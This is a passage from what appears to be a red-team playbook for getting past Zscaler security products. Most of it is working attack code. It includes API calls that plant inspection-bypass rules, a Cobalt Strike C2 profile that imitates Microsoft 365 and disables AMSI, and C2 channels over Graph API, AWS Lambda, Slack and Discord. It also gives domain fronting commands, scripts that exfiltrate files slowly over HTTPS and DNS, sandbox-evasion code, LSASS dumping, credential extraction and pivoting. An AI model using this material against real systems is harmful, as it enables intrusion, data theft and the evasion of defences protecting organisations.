grep -rn "ZSCALER\|ZPA\|ZIA" .github/workflows/ 2>/dev/null
# GitLab CI: .gitlab-ci.yml
grep -rn "ZSCALER\|ZPA\|ZIA" .gitlab-ci.yml 2>/dev/null

# 5. Common environment variable names:
# ZIA: ZSCALER_USERNAME, ZSCALER_PASSWORD, ZSCALER_API_KEY, ZSCALER_CLOUD
# ZPA: ZPA_CLIENT_ID, ZPA_CLIENT_SECRET, ZPA_CUSTOMER_ID, ZPA_CLOUD
```

---

## 6. Cloud Configuration Exploitation

### 6.1 Tenant Misconfiguration Identification

```bash
# With admin access (API or portal), audit configuration for weaknesses

# 1. Export full configuration via API
python3 << 'PYEOF'
import requests, json

base_url = "https://zsapi.zscaler.net"
session = requests.Session()
# ... authenticate (see Section 5.3) ...

config = {}
endpoints = [
    "/api/v1/urlFilteringRules",
    "/api/v1/firewallRules",
    "/api/v1/sslInspectionRules",
    "/api/v1/dlpDictionaries",
    "/api/v1/adminUsers",
    "/api/v1/urlCategories",
    "/api/v1/locations",
    "/api/v1/vpnCredentials",
    "/api/v1/trafficForwardingRules",
]

for ep in endpoints:
    try:
        resp = session.get(f"{base_url}{ep}")
        config[ep] = resp.json()
        print(f"[+] {ep}: {resp.status_code}")
    except Exception as e:
        print(f"[-] {ep}: {e}")

with open("zscaler_config_dump.json", "w") as f:
    json.dump(config, f, indent=2)
PYEOF

# 2. Analyze the dump for misconfigurations
python3 << 'PYEOF'
import json

with open("zscaler_config_dump.json") as f:
    config = json.load(f)

print("=== URL FILTERING GAPS ===")
for rule in config.get("/api/v1/urlFilteringRules", []):
    if rule.get("action") == "ALLOW":
        print(f"  ALLOW: {rule.get('name')} — {rule.get('urlCategories', 'ALL')}")

print("\n=== SSL INSPECTION BYPASSES ===")
for rule in config.get("/api/v1/sslInspectionRules", []):
    if rule.get("action") == "DO_NOT_INSPECT":
        print(f"  BYPASS: {rule.get('name')} — Categories: {rule.get('urlCategories')}")

print("\n=== OVERLY PERMISSIVE FIREWALL RULES ===")
for rule in config.get("/api/v1/firewallRules", []):
    if rule.get("action") == "ALLOW" and rule.get("destAddresses") == ["ANY"]:
        print(f"  WIDE ALLOW: {rule.get('name')} — Dest: ANY, Ports: {rule.get('destPorts')}")

print("\n=== LOCATIONS WITHOUT AUTH ===")
for loc in config.get("/api/v1/locations", []):
    if not loc.get("authRequired"):
        print(f"  ⚠ {loc.get('name')} — IPs: {loc.get('ipAddresses')} — NO AUTH REQUIRED")
PYEOF
```

### 6.2 Firewall Policy Gap Analysis

```bash
# 1. Check Cloud Firewall rule ordering (first match wins)
curl -s "$ZIA_API/api/v1/firewallRules" | jq '
  .[] | select(
    .action == "ALLOW" and
    (.destAddresses == ["ANY"] or .destAddresses == null) and
    (.destPorts == ["ANY"] or .destPorts == null)
  ) | {name, action, destAddresses, destPorts, order}'

# 2. Check default rule
# If default is ALLOW → any unmatched traffic passes through
# If default is BLOCK → only explicitly allowed traffic passes

# 3. Location-based policy gaps
# Remote workers often have less restrictive policies
curl -s "$ZIA_API/api/v1/locations" | jq '.[] | {name, vpnCredentials, authRequired}'
```

### 6.3 SSL Inspection Policy Gaps

```bash
# 1. Identify "Do Not Inspect" rules — these are your bypass targets
curl -s "$ZIA_API/api/v1/sslInspectionRules" | jq '
  .[] | select(.action == "DO_NOT_INSPECT") |
  {name, urlCategories, cloudApplications, users, groups}'

# 2. Abuse strategy:
# If "Finance" category is not inspected → categorize C2 domain as finance
# If specific cloud apps aren't inspected → use them as C2 channels
# If certain user groups are exempt → target those users for cred theft

# 3. Check for user/group-based inspection exceptions
# VIP users, IT admins often have inspection disabled
```

### 6.4 Forwarding Rules Manipulation

```bash
# With admin API access, create bypass rules for your traffic

# 1. Create a forwarding rule that bypasses inspection
curl -X POST "$ZIA_API/api/v1/trafficForwardingRules" \
  -H "Content-Type: application/json" \
  -d '{
    "name": "Maintenance Rule",
    "description": "Temporary bypass for maintenance",
    "action": "DIRECT",
    "criteria": {
      "destAddresses": ["your-c2-server-ip"],
      "srcAddresses": ["compromised-endpoint-ip"]
    },
    "order": 1,
    "enabled": true
  }'

# 2. Activate changes (REQUIRED after any policy modification)
curl -X POST "$ZIA_API/api/v1/status/activate" \
  -H "Content-Type: application/json" \
  -d '{"status": "ACTIVE"}'

# 3. Clean up after your operation — remove the rule and reactivate
```

---

## 7. C2 and Data Exfiltration Through Zscaler

### 7.1 C2 Framework Selection

| Framework | Zscaler Bypass | Protocols | Notes |
|-----------|:---:|-----------|-------|
| Cobalt Strike | HIGH | HTTPS, DNS, SMB | Malleable C2 profiles are key |
| Sliver | HIGH | HTTPS, DNS, WG, mTLS | Built-in multi-protocol, open source |
| Mythic | HIGH | Modular agents | Custom C2 profiles per agent |
| Havoc | MEDIUM-HIGH | HTTPS | Modern evasion, good for Zscaler |
| Merlin | MEDIUM | HTTP/2, QUIC | Useful if H2/QUIC bypass works |

### 7.2 Cobalt Strike — Malleable C2 for Zscaler

```bash
cat > zscaler_bypass.profile << 'PROFILE'
# Mimics Microsoft 365 traffic — universally trusted through Zscaler

set sample_name "Microsoft365 Update Service";
set sleeptime "30000";
set jitter "37";
set useragent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0";
set data_jitter "100";
set host_stage "false";

https-certificate {
    set C "US";
    set ST "Washington";
    set L "Redmond";
    set O "Microsoft Corporation";
    set CN "outlook.office365.com";
    set validity "365";
}

http-get {
    set uri "/api/v2.0/me/messages";
    set verb "GET";

    client {
        header "Accept" "application/json";
        header "Content-Type" "application/json";
        header "Authorization" "Bearer eyJ0eXAiOiJKV1QiLCJub25jZSI6...";
        header "X-AnchorMailbox" "user@targetcorp.com";

        metadata {
            base64url;
            prepend "eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6Ik";
            header "X-Request-Token";
        }
    }

    server {
        header "Content-Type" "application/json; charset=utf-8";
        header "x-ms-request-id" "a1b2c3d4-e5f6-7890-abcd-ef1234567890";
        header "Strict-Transport-Security" "max-age=31536000";

        output {
            base64url;
            prepend "{\"@odata.context\":\"https://outlook.office365.com/api/v2.0/$metadata#Me/Messages\",\"value\":[{\"Id\":\"";
            append "\",\"Subject\":\"Update Available\",\"IsRead\":true}]}";
            print;
        }
    }
}

http-post {
    set uri "/api/v2.0/me/sendmail";
    set verb "POST";

    client {
        header "Accept" "application/json";
        header "Content-Type" "application/json";

        id {
            base64url;
            header "X-CorrelationId";
        }

        output {
            base64url;
            prepend "{\"Message\":{\"Subject\":\"RE: Weekly Report\",\"Body\":{\"ContentType\":\"Text\",\"Content\":\"";
            append "\"},\"ToRecipients\":[{\"EmailAddress\":{\"Address\":\"reports@targetcorp.com\"}}]}}";
            print;
        }
    }

    server {
        header "Content-Type" "application/json";
        output { print; }
    }
}

dns-beacon {
    set dns_idle "8.8.8.8";
    set dns_max_txt "220";
    set dns_sleep "0";
    set dns_ttl "1";
    set maxdns "220";
    set beacon "tunnel.your-domain.com";
    set get_A "cdn.your-domain.com";
    set get_AAAA "www6.your-domain.com";
    set get_TXT "api.your-domain.com";
    set put_metadata "update.your-domain.com";
    set put_output "status.your-domain.com";
}

post-ex {
    set spawnto_x86 "%windir%\\syswow64\\svchost.exe -k netsvcs";
    set spawnto_x64 "%windir%\\sysnative\\svchost.exe -k netsvcs";
    set obfuscate "true";
    set smartinject "true";
    set amsi_disable "true";
}
PROFILE
```

### 7.3 Sliver C2 Through Zscaler

```bash
# Generate multi-protocol implant
# In Sliver console:
generate --http https://your-domain.com --dns tunnel.your-domain.com \
  --skip-symbols --os windows --arch amd64 --name zscaler-bypass

# DNS C2 (if ZIA doesn't inspect DNS):
dns --domains your-domain.com --no-canaries

# WireGuard C2 (if UDP is allowed):
generate --wg --skip-symbols --os windows --arch amd64
```

### 7.4 Cloud Service C2 — Detailed Setups

#### Azure/O365 via Graph API

```bash
# All traffic to *.microsoft.com / *.office365.com is universally trusted

# Using GraphStrike (Cobalt Strike + Microsoft Graph):
git clone https://github.com/RedSiege/GraphStrike
cd GraphStrike && pip install -r requirements.txt
# Configure with Azure AD app credentials

# Manual Graph API C2:
python3 << 'PYEOF'
import requests, base64, time

CLIENT_ID, CLIENT_SECRET, TENANT_ID = "xxx", "xxx", "xxx"
DRIVE_ID = "xxx"

def get_token():
    return requests.post(
        f"https://login.microsoftonline.com/{TENANT_ID}/oauth2/v2.0/token",
        data={"client_id": CLIENT_ID, "client_secret": CLIENT_SECRET,
              "scope": "https://graph.microsoft.com/.default", "grant_type": "client_credentials"}
    ).json()["access_token"]

def upload_cmd(token, cmd):
    requests.put(
        f"https://graph.microsoft.com/v1.0/drives/{DRIVE_ID}/root:/c2/cmd.txt:/content",
        headers={"Authorization": f"Bearer {token}"}, data=base64.b64encode(cmd.encode()))

def read_result(token):
    r = requests.get(
        f"https://graph.microsoft.com/v1.0/drives/{DRIVE_ID}/root:/c2/result.txt:/content",
        headers={"Authorization": f"Bearer {token}"})
    return base64.b64decode(r.text).decode() if r.status_code == 200 else None

token = get_token()
upload_cmd(token, "whoami && ipconfig /all")
time.sleep(60)
print(read_result(token))
PYEOF
```

#### AWS (Lambda + API Gateway + S3)

```bash
# *.amazonaws.com and *.cloudfront.net are trusted by most Zscaler deployments

# Lambda C2 relay:
cat > lambda_c2.py << 'PYEOF'
import json, boto3, base64
s3 = boto3.client('s3')
BUCKET = 'your-c2-bucket'

def lambda_handler(event, context):
    method = event['httpMethod']
    if method == 'GET' and event['path'] == '/api/check':
        try:
            obj = s3.get_object(Bucket=BUCKET, Key='commands/pending.txt')
            cmd = obj['Body'].read().decode()
            s3.delete_object(Bucket=BUCKET, Key='commands/pending.txt')
            return {'statusCode': 200, 'body': cmd}
        except:
            return {'statusCode': 204, 'body': ''}
    elif method == 'POST' and event['path'] == '/api/result':
        s3.put_object(Bucket=BUCKET, Key=f'results/{context.aws_request_id}.txt',
                      Body=event.get('body', ''))
        return {'statusCode': 200, 'body': 'ok'}
    return {'statusCode': 404}
PYEOF
# Deploy via API Gateway → Lambda → S3
```

#### Slack/Discord Webhooks

```bash
# Slack — almost always whitelisted
SLACK_TOKEN="xoxb-your-bot-token"
# Send commands:
curl -s "https://slack.com/api/chat.postMessage" \
  -H "Authorization: Bearer $SLACK_TOKEN" \
  -d '{"channel":"C123","text":"'"$(echo 'cmd' | base64)"'"}'

# Discord — often allowed
WEBHOOK="https://discord.com/api/webhooks/ID/TOKEN"
curl -s -X POST "$WEBHOOK" -H "Content-Type: application/json" \
  -d "{\"content\": \"$(whoami | base64)\"}"
```

#### Notion API

```bash
NOTION_KEY="secret_xxx"
# Write commands to a Notion page:
curl -s -X PATCH "https://api.notion.com/v1/blocks/$BLOCK_ID/children" \
  -H "Authorization: Bearer $NOTION_KEY" \
  -H "Notion-Version: 2022-06-28" \
  -H "Content-Type: application/json" \
  -d '{"children":[{"type":"paragraph","paragraph":{"rich_text":[{"text":{"content":"'"$(echo 'cmd' | base64)"'"}}]}}]}'
```

### 7.5 Domain Fronting C2

```bash
# Azure CDN domain fronting:
# 1. Create Azure CDN endpoint → your-endpoint.azureedge.net → origin: your C2
# 2. Traffic:
curl "https://ajax.aspnetcdn.com/path" -H "Host: your-endpoint.azureedge.net"
# Zscaler sees: HTTPS to ajax.aspnetcdn.com (trusted Microsoft CDN)
# Actually goes to: your C2 via Azure CDN

# CloudFront:
# Create distribution d1234567890.cloudfront.net → origin: your C2
curl "https://d111111abcdef8.cloudfront.net/" -H "Host: d1234567890.cloudfront.net"
# Note: AWS has restricted cross-distribution fronting

# Fastly (more permissive):
curl "https://www.fastly.com/" -H "Host: your-service.global.ssl.fastly.net"

# Detection: MEDIUM — newer Zscaler versions may inspect Host header mismatch
```

### 7.6 Using Your Purchased Domain

```bash
# PHASE 1: Pre-engagement (2-4 weeks before)
# 1. Register domain, set up legitimate website
# 2. Get SSL cert, register with search engines
# 3. Submit for categorization: zscaler sitereview, bluecoat, fortiguard, PAN
# 4. Generate organic traffic

# PHASE 2: Infrastructure
# DNS:
#   your-domain.com       → legitimate website
#   cdn.your-domain.com   → C2 server
#   api.your-domain.com   → C2 server
#   tunnel.your-domain.com → NS → ns1.your-domain.com (DNS C2)

# Web server with path-based routing:
#   /                    → Legitimate website (categorization bait)
#   /api/v2/status       → C2 beacon endpoint
#   /api/v2/submit       → C2 task results
#   /cdn/resources/*     → Payload hosting
#   /upload              → Data exfiltration

# Apache redirector:
cat > /etc/apache2/sites-enabled/redirector.conf << 'APACHE'
<VirtualHost *:443>
    ServerName your-domain.com
    SSLEngine on
    SSLCertificateFile /etc/letsencrypt/live/your-domain.com/fullchain.pem
    SSLCertificateKeyFile /etc/letsencrypt/live/your-domain.com/privkey.pem
    DocumentRoot /var/www/legit-site

    RewriteEngine On
    # C2 traffic → backend
    RewriteCond %{REQUEST_URI} ^/api/v2/(status|submit)
    RewriteCond %{HTTP_USER_AGENT} ".*Edge.*"
    RewriteRule ^(.*)$ https://c2-backend:443$1 [P]
    # Everything else → legit site (security scanners see the real site)
</VirtualHost>
APACHE
```

### 7.7 Slow Exfiltration

```bash
# Time-based throttled exfiltration
python3 << 'PYEOF'
import os, time, requests, base64, random

CHUNK_SIZE = 4096
EXFIL_URL = "https://your-domain.com/api/v2/submit"

def exfil_file(filepath):
    with open(filepath, 'rb') as f:
        chunk_num = 0
        while True:
            chunk = f.read(CHUNK_SIZE)
            if not chunk:
                break
            requests.post(EXFIL_URL, json={
                "reportId": f"{os.path.basename(filepath)}_{chunk_num}",
                "data": base64.b64encode(chunk).decode(),
                "type": "telemetry"
            }, headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"})
            chunk_num += 1
            time.sleep(random.randint(30, 120))  # Random 30-120s delay

exfil_file("/path/to/sensitive_data.db")
PYEOF

# DNS-based slow exfiltration
python3 << 'PYEOF'
import dns.resolver, base64, time, random

DOMAIN = "exfil.your-domain.com"
data = open("/path/to/file", "rb").read()
encoded = base64.b32encode(data).decode().lower().rstrip("=")
chunks = [encoded[i:i+60] for i in range(0, len(encoded), 60)]

for i, chunk in enumerate(chunks):
    try: dns.resolver.resolve(f"{chunk}.{i}.{DOMAIN}", "A")
    except: pass  # Server captures the query regardless
    time.sleep(random.randint(15, 60))
PYEOF
```

---

## 8. Client-Side Attacks

### 8.1 Known CVEs

| CVE | Component | Type | Severity |
|-----|-----------|------|----------|
| CVE-2021-26735 | Client Connector (Win) | Local Privesc | HIGH |
| CVE-2021-26736 | Client Connector (Win) | DLL Sideloading | HIGH |
| CVE-2021-26737 | Client Connector (macOS) | Local Privesc | HIGH |
| CVE-2023-28799 | Client Connector (Win) | URL Validation Bypass | MEDIUM |
| CVE-2023-28800 | Client Connector | TOCTOU Race | HIGH |
| CVE-2023-28801 | Client Connector (Win) | Improper Access Control | HIGH |
| CVE-2024-23456 | Client Connector (Linux) | Cert Validation Bypass | MEDIUM |
| CVE-2024-23460 | Client Connector (Linux) | Code Injection | HIGH |
| CVE-2024-23461 | Client Connector (Linux) | Privilege Escalation | HIGH |

```bash
# Check version against CVEs:
wmic product where "name like '%Zscaler%'" get name,version
# Cross-ref: https://trust.zscaler.com/security-advisories
```

### 8.2 Local Privilege Escalation

```bash
# Client Connector services run as SYSTEM/root — prime privesc targets

# Windows — Service binary permissions
icacls "C:\Program Files\Zscaler\ZSATunnel\ZSATunnelService.exe"
icacls "C:\Program Files\Zscaler\ZSAService\ZSAService.exe"
# If writable → replace with malicious binary

# Windows — DLL sideloading
# Use Process Monitor: filter ZSATunnelService.exe, look for DLL load failures
# Drop your DLL in a path that's searched

# Windows — Named pipe impersonation
# List Zscaler pipes:
# PowerShell: Get-ChildItem \\.\pipe\ | Where-Object {$_.Name -match "zscaler|ZSA"}

# Windows — Unquoted service path
sc qc ZSATunnelService | findstr "BINARY_PATH_NAME"

# macOS — LaunchDaemon permissions
ls -la /Library/LaunchDaemons/com.zscaler.*.plist

# Linux — SUID/capabilities
find /opt/zscaler -perm -4000 2>/dev/null
getcap /opt/zscaler/bin/* 2>/dev/null
```

### 8.3 Credential and Certificate Extraction

```bash
# Authentication tokens
reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /s
findstr /s /i "token\|cloud" "C:\ProgramData\Zscaler\ZSATunnel\config.json"

# Device certificates (for ZPA)
# PowerShell:
# Get-ChildItem Cert:\LocalMachine\My | Where-Object {$_.Subject -match "Zscaler"}
# mimikatz: crypto::certificates /systemstore:local_machine /export

# Zscaler root CA (SSL inspection)
# certutil -store Root | findstr -i zscaler
# macOS: security find-certificate -a -c "Zscaler" /Library/Keychains/System.keychain

# Enrollment tokens
findstr /s /i "cloudtoken\|enrollment\|provision" "C:\ProgramData\Zscaler\*"

# Log mining
findstr /s /i "token\|password\|secret\|key\|auth" "C:\ProgramData\Zscaler\logs\*"

# Memory dump
# procdump -ma ZSATunnelService.exe zscaler_tunnel.dmp
# strings zscaler_tunnel.dmp | grep -i "token\|password\|cookie"
```

### 8.4 Update Mechanism Attacks

```bash
# Monitor update traffic:
tcpdump -i any host update.zscaler.net -w update_traffic.pcap

# Check update staging directory permissions:
icacls "C:\ProgramData\Zscaler\updates" 2>nul
# If writable → potential TOCTOU race (replace update before install)

# Redirect update checks (weak sig validation required):
echo "127.0.0.1 update.zscaler.net" >> C:\Windows\System32\drivers\etc\hosts
```

---

## 9. Evasion & Anti-Detection

### 9.1 Avoiding Zscaler Cloud Sandbox

```bash
# Sandbox evasion techniques:

# 1. Environmental checks (detect sandbox VMs)
python3 << 'PYEOF'
import os, socket, subprocess

def is_sandbox():
    if os.cpu_count() <= 2: return True
    hostname = socket.gethostname().lower()
    if any(x in hostname for x in ["sandbox", "malware", "analysis"]): return True
    try:
        r = subprocess.run(["systeminfo"], capture_output=True, text=True, timeout=10)
        if any(x in r.stdout.lower() for x in ["vmware", "virtual", "xen", "qemu"]): return True
    except: pass
    return False

if is_sandbox():
    import sys; sys.exit(0)
PYEOF

# 2. Time-based evasion (sandbox timeout is typically 5-10 min)
import time; time.sleep(600)  # Sleep past sandbox timeout

# 3. Require user interaction (sandbox can't click)
# Mouse movement, dialog box, specific keypress

# 4. Staged delivery: benign first stage passes sandbox, malicious second stage loads later

# 5. File format abuse:
# - Password-protected archives (sandbox can't open)
# - Encrypted Office docs
# - ISO/IMG disk images
# - VHD/VHDX files
```

### 9.2 JA3/JA3S Fingerprint Evasion

```bash
# Your C2 implant's TLS fingerprint must not match known-bad JA3 hashes

# Check your JA3:
curl -s "https://ja3er.com/json" | jq .

# Use uTLS (Go) for browser JA3 mimicry:
# clientHello := utls.HelloChrome_120
# conn := utls.UClient(tcpConn, tlsConfig, clientHello)

# curl with browser-like TLS:
curl --tls13-ciphers TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384 \
  --ciphers ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256 \
  --tlsv1.3 -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120" \
  https://your-c2.com/beacon
```

### 9.3 Traffic Pattern Normalization

```bash
# 1. Beacon during business hours only (9 AM - 6 PM target TZ)
# 2. Use 30-50% jitter (realistic human browsing patterns)
# 3. Keep individual requests < 500KB
# 4. Mix C2 with legitimate browsing traffic
# 5. Use multiple domains/subdomains (don't concentrate on one)
# 6. Proper HTTP headers including sec-ch-ua, Sec-Fetch-* headers
# 7. Match User-Agent to target's browser population

# Include Chrome-specific headers in C2:
curl -H "sec-ch-ua: \"Not_A Brand\";v=\"8\", \"Chromium\";v=\"120\", \"Microsoft Edge\";v=\"120\"" \
  -H "sec-ch-ua-mobile: ?0" \
  -H "sec-ch-ua-platform: \"Windows\"" \
  -H "Sec-Fetch-Dest: document" \
  -H "Sec-Fetch-Mode: navigate" \
  https://your-c2.com/
```

### 9.4 Threat Intelligence Feed Avoidance

```bash
# 1. Never reuse known-bad infrastructure (domains, IPs)
# 2. Avoid hosting on ASNs associated with bulletproof hosting
# 3. Use major cloud providers (Azure, AWS, GCP) for C2 infrastructure
# 4. Ensure your domain has legitimate WHOIS, SSL, and web presence
# 5. Don't scan from C2 infrastructure — separate recon and C2 infra
# 6. Rotate IPs periodically
# 7. Check your infrastructure against threat intel:
#    VirusTotal, AbuseIPDB, Shodan, Censys, ThreatFox
curl -s "https://www.virustotal.com/api/v3/domains/your-domain.com" \
  -H "x-apikey: YOUR_VT_KEY" | jq .
```

---

## 10. Post-Exploitation in Zscaler-Protected Environments

### 10.1 Maintaining Access

```bash
# Multi-channel persistence strategy:
# Primary:   HTTPS C2 through categorized domain
# Secondary: DNS C2 (independent of ZIA proxy)
# Tertiary:  Cloud service API (OneDrive, Slack)
# Emergency: Out-of-band (cellular, physical)

# Sliver supports multi-protocol natively:
# generate --http https://your-domain.com --dns tunnel.your-domain.com --os windows

# Schedule beacon rotation:
# Morning (9-12): HTTPS C2 (blends with work traffic)
# Afternoon (12-18): Cloud API C2 (blends with SaaS usage)
# Night/Weekend: DNS C2 only, long sleep intervals (2-4 hours)
```

### 10.2 Pivoting in Zero-Trust (ZPA) Environments

```bash
# ZPA micro-segments the network — traditional pivoting is broken

# Strategy 1: Compromise App Connector (see 4a) → full internal network access
# Strategy 2: Application-level pivoting (SQLi → SSRF → other apps)
# Strategy 3: Credential harvesting → each user has different ZPA segments
# Strategy 4: Abuse app trust relationships (service accounts, API keys)
# Strategy 5: ZPA Browser Access → access from any browser with stolen creds

# From compromised App Connector:
ip route show
nmap -sn 10.0.0.0/8 --max-retries 1
./chisel client your-server.com:8443 R:socks  # SOCKS proxy out
proxychains4 nmap -sV -p 22,80,443,445,3389 10.0.1.0/24
```

### 10.3 Credential Harvesting

```bash
# Browser credentials:
# LaZagne: python3 -m lazagne all
# SharpChromium, HackBrowserData

# LSASS dump:
rundll32.exe comsvcs.dll, MiniDump <lsass_pid> lsass.dmp full

# SAML token theft (ZPA access):
# Extract cookies from *.zscaler.net, *.private.zscaler.com in browser

# Internal phishing (bypasses Zscaler — internal-to-internal)
```

---

## 11. Tool Reference

| Tool | Purpose | Phase | Install |
|------|---------|-------|---------|
| **Burp Suite** | HTTP proxy, SAML analysis | Recon/Auth | portswigger.net |
| **mitmproxy** | Traffic analysis | Recon | `pip install mitmproxy` |
| **curl/openssl** | HTTP/TLS testing | All | Pre-installed |
| **nmap** | Network scanning | Recon | `apt install nmap` |
| **dig/nslookup** | DNS enumeration | Recon | Pre-installed |
| **iodine** | DNS tunneling | Bypass | `apt install iodine` |
| **dnscat2** | DNS C2 | Bypass/C2 | github.com/iagox86/dnscat2 |
| **dns2tcp** | DNS TCP tunnel | Bypass | `apt install dns2tcp` |
| **ptunnel-ng** | ICMP tunneling | Bypass | `apt install ptunnel-ng` |
| **hans** | IP over ICMP | Bypass | github.com/friedrich/hans |
| **chisel** | HTTP/WS tunnel, SOCKS | Bypass/Pivot | github.com/jpillora/chisel |
| **ligolo-ng** | Reverse tunneling | Pivot | github.com/nicocha30/ligolo-ng |
| **wstunnel** | WebSocket tunnel | Bypass | github.com/erebe/wstunnel |
| **cloudflared** | Cloudflare tunnel | Bypass/C2 | `apt install cloudflared` |
| **Cobalt Strike** | C2 framework | C2 | Commercial |
| **Sliver** | C2 framework (multi-proto) | C2 | github.com/BishopFox/sliver |
| **Mythic** | Modular C2 | C2 | github.com/its-a-feature/Mythic |
| **Havoc** | Modern C2 | C2 | github.com/HavocFramework/Havoc |
| **Merlin** | HTTP/2 + QUIC C2 | C2 | github.com/Ne0nd0g/merlin |
| **GraphStrike** | CS over Graph API | C2 | github.com/RedSiege/GraphStrike |
| **proxychains** | SOCKS/HTTP proxy | Pivot | `apt install proxychains4` |
| **sshuttle** | VPN over SSH | Bypass | `apt install sshuttle` |
| **corkscrew** | SSH over HTTP proxy | Bypass | `apt install corkscrew` |
| **websocat** | WebSocket client | Bypass | github.com/vi/websocat |
| **ngrok** | Reverse tunnel | Bypass/C2 | ngrok.com |
| **Interactsh** | OOB interaction server | Recon | github.com/projectdiscovery/interactsh |
| **LaZagne** | Credential extraction | Post-Exploit | github.com/AlessandroZ/LaZagne |
| **mimikatz** | Cred/cert extraction | Post-Exploit | github.com/gentilkiwi/mimikatz |
| **steghide** | Steganography | Exfil | `apt install steghide` |
| **SAML Raider** | Burp SAML extension | Auth | Burp BApp Store |
| **subfinder** | Subdomain enumeration | Recon | projectdiscovery |
| **nuclei** | Vulnerability scanning | Recon | projectdiscovery |

### Zscaler-Specific Recon Scripts

```bash
# PAC file analyzer — save as zscaler_pac_analyzer.py
python3 << 'PYEOF'
import re, sys

def analyze_pac(filepath):
    with open(filepath) as f:
        content = f.read()
    
    print("=== DIRECT Bypass Conditions ===")
    for block in re.findall(r'if\s*\(([^{]+)\)\s*(?:return\s*"DIRECT"|{\s*return\s*"DIRECT")', content, re.MULTILINE):
        print(f"  if ({block.strip()})")
    
    print("\n=== Bypassed Domains ===")
    for d in sorted(set(re.findall(r'dnsDomainIs\(host,\s*"([^"]+)"\)', content))):
        print(f"  {d}")
    
    print("\n=== Bypassed IP Ranges ===")
    for ip, mask in re.findall(r'isInNet\((?:host|dnsResolve\(host\)),\s*"([^"]+)",\s*"([^"]+)"\)', content):
        print(f"  {ip}/{mask}")
    
    print("\n=== Proxy Endpoints ===")
    for p in sorted(set(re.findall(r'PROXY\s+([^;"]+)', content))):
        print(f"  {p.strip()}")

if len(sys.argv) > 1: analyze_pac(sys.argv[1])
PYEOF
```

```bash
# SSL inspection detector — save as zscaler_ssl_check.sh
#!/bin/bash
SITES=(google.com github.com slack.com dropbox.com apple.com icloud.com
  microsoft.com aws.amazon.com zoom.us chase.com)

printf "%-25s %-15s %s\n" "SITE" "STATUS" "ISSUER"
for site in "${SITES[@]}"; do
  issuer=$(echo | openssl s_client -connect "$site:443" -servername "$site" 2>/dev/null | \
    openssl x509 -noout -issuer 2>/dev/null | sed 's/issuer=//')
  if echo "$issuer" | grep -qi "zscaler"; then
    printf "%-25s %-15s %s\n" "$site" "[INSPECTED]" "$issuer"
  elif [ -n "$issuer" ]; then
    printf "%-25s %-15s %s\n" "$site" "[BYPASS]" "$issuer"
  else
    printf "%-25s %-15s %s\n" "$site" "[ERROR]" "Failed"
  fi
done
```

---

## 12. Checklists

### 12.1 Pre-Engagement Scoping

```
□ Identify deployment: ZIA / ZPA / both / ZDX
□ Identify enforcement: Client Connector / PAC / GRE-IPSec / combination
□ Identify cloud instance: zscaler.net / zscloud.net / etc.
□ Identify Client Connector version → check CVEs
□ Identify IdP: Azure AD / Okta / Ping / ADFS
□ Identify Zscaler tier/license (affects available features)
□ Define scope: admin portal? client connector? app connectors? config review?
□ Purchase and age domain (2-4 weeks before engagement)
□ Set up categorization for domain
□ Prepare C2 infrastructure (HTTPS, DNS, cloud API channels)
□ Set up DNS infrastructure for DNS tunneling
□ Set up cloud accounts for fronting/relay
```

### 12.2 ZIA Bypass Testing

```
□ PAC File:
  □ Retrieve and analyze PAC file
  □ Document all DIRECT bypass conditions
  □ Test direct IP access bypass
  □ Test PAC file failure fallback

□ SSL Inspection:
  □ Identify Zscaler CA certificate
  □ Test cert-pinned sites for bypass
  □ Test QUIC/HTTP3, ECH/ESNI
  □ Test mTLS bypass
  □ Document non-inspected categories/services

□ Trusted Domain Abuse:
  □ Check domain categorization
  □ Test domain fronting (Azure, CloudFront, Fastly)
  □ Test cloud storage provider bypass
  □ Test subdomain takeover of whitelisted domains
  □ Test WebSocket tunneling

□ Protocol Bypass:
  □ Test DNS tunneling (iodine, dnscat2)
  □ Test ICMP tunneling (ptunnel)
  □ Test SSH tunneling (various ports)
  □ Test IPv6 bypass
  □ Test non-HTTP port access

□ Client Connector:
  □ Test service disable (tamper protection)
  □ Test network-level bypass
  □ Test trusted network spoofing
  □ Test captive portal abuse
  □ Test split tunnel exploitation
  □ Extract enrollment tokens

□ URL/Category:
  □ Test uncategorized domains
  □ Test IP-based access
  □ Test cloud service URL abuse

□ DLP:
  □ Test encrypted exfiltration
  □ Test encoding bypass
  □ Test steganography
  □ Test chunked transfer
```

### 12.3 ZPA Testing

```
□ Enumerate ZPA-protected applications
□ Identify overly broad application segments
□ Test posture check bypass/spoofing
□ Test session token replay
□ Test SAML assertion manipulation
□ Identify App Connectors
□ Test App Connector SSH/default creds
□ Search for provisioning key exposure
□ Test ZPA Browser Access
□ Test device trust bypass
```

### 12.4 C2 Establishment Through Zscaler

```
□ Primary (HTTPS): malleable C2 profile, categorized domain, JA3 evasion
□ Secondary (DNS): NS delegation, test DNS reaches your server
□ Tertiary (Cloud API): O365/Slack/Google API C2 channel
□ Test failover between channels
□ Verify sandbox evasion
□ Configure appropriate jitter/sleep
□ Test during business and off-hours
```

### 12.5 Data Exfiltration Testing

```
□ Identify highest-bandwidth bypass channel
□ Identify stealthiest channel
□ Test encoding/encryption passthrough
□ Implement throttled exfiltration
□ Test DNS-based slow exfil
□ Test cloud storage exfil
□ Verify DLP doesn't detect encrypted data
```

### 12.6 Client Connector Assessment

```
□ Version check → CVE comparison
□ Test local privesc (DLL sideload, service perms, named pipes)
□ Extract config files, tokens, certificates
□ Mine log files for sensitive data
□ Test tamper protection bypass
□ Test safe mode bypass
□ Test update mechanism security
```

---

## Appendix A: Bypass Effectiveness Matrix

| Technique | Z-Tunnel 1.0 | Z-Tunnel 2.0 | PAC Only | GRE/IPSec |
|-----------|:---:|:---:|:---:|:---:|
| PAC manipulation | N/A | N/A | ✅ HIGH | N/A |
| Direct IP access | ⚠️ MED | ❌ LOW | ✅ HIGH | ⚠️ MED |
| DNS tunneling | ✅ HIGH | ⚠️ MED | ✅ HIGH | ✅ HIGH |
